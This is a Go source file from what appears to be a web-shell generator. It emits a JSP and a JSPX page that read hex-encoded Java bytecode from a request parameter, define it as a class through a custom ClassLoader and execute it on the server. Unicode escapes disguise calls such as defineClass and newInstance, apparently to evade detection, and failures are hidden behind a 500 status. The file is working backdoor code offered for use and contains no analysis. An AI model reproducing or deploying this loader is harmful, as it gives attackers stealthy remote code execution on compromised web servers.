package generator

const jspExecDecls = `static final Map<String,Class<?>> CC=new ConcurrentHashMap<String,Class<?>>();
static class L extends \u0043lassLoader{
public L(){super(Thread.currentThread().getContext\u0043lassLoader());}
public Class<?> apply(byte[] b){return \u0064\u0065\u0066\u0069\u006e\u0065Class(null,b,0,b.length);}
}`

const jspExecScript = `try{
String e=request.getParameter("e"),p=request.getParameter("p");
String w=null;try{w=application.getRealPath(request.getServletPath());if(w==null)w=application.getRealPath("/");}catch(Throwable x){}
byte[] a=new java.math.BigInteger(e,16).toByteArray();
Class<?> c=CC.get(e);
if(c==null){c=new L().apply(Arrays.copyOfRange(a,1,a.length));if(CC.size()>8)CC.clear();CC.put(e,c);}
out.print(((Callable<String>)c.getConstructors()[0].new\u0049nstance((Object)p,(Object)w,(Object)new L())).call());
}catch(Throwable t){response.setStatus(500);}`

// jspExecShell 生成 JSP 预编译执行器（ASEX）的极简 loader 壳。
// 页面指令与声明块之间不留换行：JSP 元素之间的模板文本会被原样输出，污染响应。
func jspExecShell() (string, error) {
	return `<%@ page contentType="text/html; charset=UTF-8" pageEncoding="UTF-8" import="java.util.*,java.util.concurrent.*" %><%!` +
		jspExecDecls + `
%><%` + jspExecScript + `
%>
`, nil
}

// jspxExecShell 是同一 loader 的 JSPX（XML 语法）版本。
func jspxExecShell() (string, error) {
	return `<?xml version="1.0" encoding="UTF-8"?>
<jsp:root xmlns:jsp="http://java.sun.com/JSP/Page" version="2.0">
<jsp:directive.page contentType="text/html; charset=UTF-8" pageEncoding="UTF-8" import="java.util.*,java.util.concurrent.*"/>
<jsp:declaration><![CDATA[` + jspExecDecls + `]]></jsp:declaration>
<jsp:scriptlet><![CDATA[` + jspExecScript + `]]></jsp:scriptlet>
</jsp:root>
`, nil
}
